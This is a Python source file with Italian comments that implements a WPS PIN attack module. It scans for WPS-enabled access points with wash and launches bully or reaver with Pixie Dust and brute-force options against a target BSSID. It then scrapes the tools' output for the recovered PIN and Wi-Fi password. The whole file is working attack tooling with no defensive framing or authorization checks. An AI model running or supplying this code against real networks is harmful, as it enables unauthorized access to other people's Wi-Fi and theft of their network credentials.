"""
WPS PIN brute-force attack.
"""

import subprocess
import threading
import re
import time


class WPSAttack:
    """Attacco WPS PIN usando bully o reaver."""

    PIXIE_PINS = [
        "12345670", "12345671", "12345672", "12345673",
        "00000000", "11111111", "22222222", "33333333",
        "44444444", "55555555", "66666666", "77777777",
        "88888888", "99999999",
    ]

    def __init__(self, interface):
        self.interface = interface
        self.process = None
        self.running = False
        self.result = None
        self.callback = None

    def scan_wps(self, target_bssid, callback=None):
        """Esegue scan WPS usando wash."""
        self.callback = callback
        
        result = subprocess.run(
            ['wash', '-i', self.interface, '-a'],
            capture_output=True, text=True, timeout=30
        )
        
        parsed = self._parse_wash_output(result.stdout)
        return parsed

    def _parse_wash_output(self, output):
        """Analizza output di wash."""
        results = []
        lines = output.split('\n')
        for line in lines:
            match = re.match(
                r'^([0-9A-Fa-f:]{17})\s+(\d+)\s+(\d+)\s+(\S+)\s+(\d+\.\d+)\s+(.*)',
                line
            )
            if match:
                results.append({
                    'bssid': match.group(1),
                    'channel': match.group(2),
                    'signal': match.group(5),
                    'wps_version': match.group(3),
                    'locked': 'Yes' in line,
                    'essid': match.group(6).strip()
                })
        return results

    def start_bruteforce(self, target_bssid, target_channel, 
                         target_essid, use_pixie=True, callback=None):
        """
        Avvia brute-force WPS PIN.
        
        Args:
            target_bssid: BSSID target
            target_channel: Canale
            target_essid: ESSID
            use_pixie: Usa pixie dust attack
            callback: Callback stato
        """
        self.callback = callback
        self.running = True
        
        # Sintonizza sul canale
        subprocess.run(
            ['iwconfig', self.interface, 'channel', target_channel],
            capture_output=True, timeout=5
        )
        
        if use_pixie:
            # Usa bully con pixie dust
            cmd = [
                'bully',
                '-b', target_bssid,
                '-e', target_essid,
                '-c', target_channel,
                '-L',  # Pixie dust attack
                '-F',  # Force
                '-B',  # Brute force
                '-v', '3',
                self.interface
            ]
        else:
            # Usa reaver standard
            cmd = [
                'reaver',
                '-i', self.interface,
                '-b', target_bssid,
                '-e', target_essid,
                '-c', target_channel,
                '-vv',
                '-K',  # Pixie dust
            ]
        
        thread = threading.Thread(
            target=self._run_attack,
            args=(cmd,),
            daemon=True
        )
        thread.start()

    def _run_attack(self, cmd):
        """Esegue l'attacco in thread."""
        self.process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1
        )
        
        for line in iter(self.process.stdout.readline, ''):
            if not self.running:
                self.process.terminate()
                break
            if self.callback:
                self.callback(line.strip())
            
            # Cerca il PIN trovato
            if 'WPS PIN' in line or 'pin' in line.lower():
                match = re.search(r'pin[:\s]+["\']?(\d{8})["\']?', line, re.I)
                if match:
                    self.result = match.group(1)
            
            # Cerca la password
            if 'password' in line.lower() or 'key' in line.lower():
                match = re.search(r'password[:\s]+["\']?(\S+)["\']?', line, re.I)
                if match:
                    self.result = f"PASSWORD:{match.group(1)}"
        
        self.process.wait()
        self.running = False

    def stop_attack(self):
        """Ferma l'attacco."""
        self.running = False
        if self.process:
            self.process.terminate()
            try:
                self.process.wait(timeout=5)
            except:
                self.process.kill()

    def get_result(self):
        """Restituisce il risultato."""
        return self.result
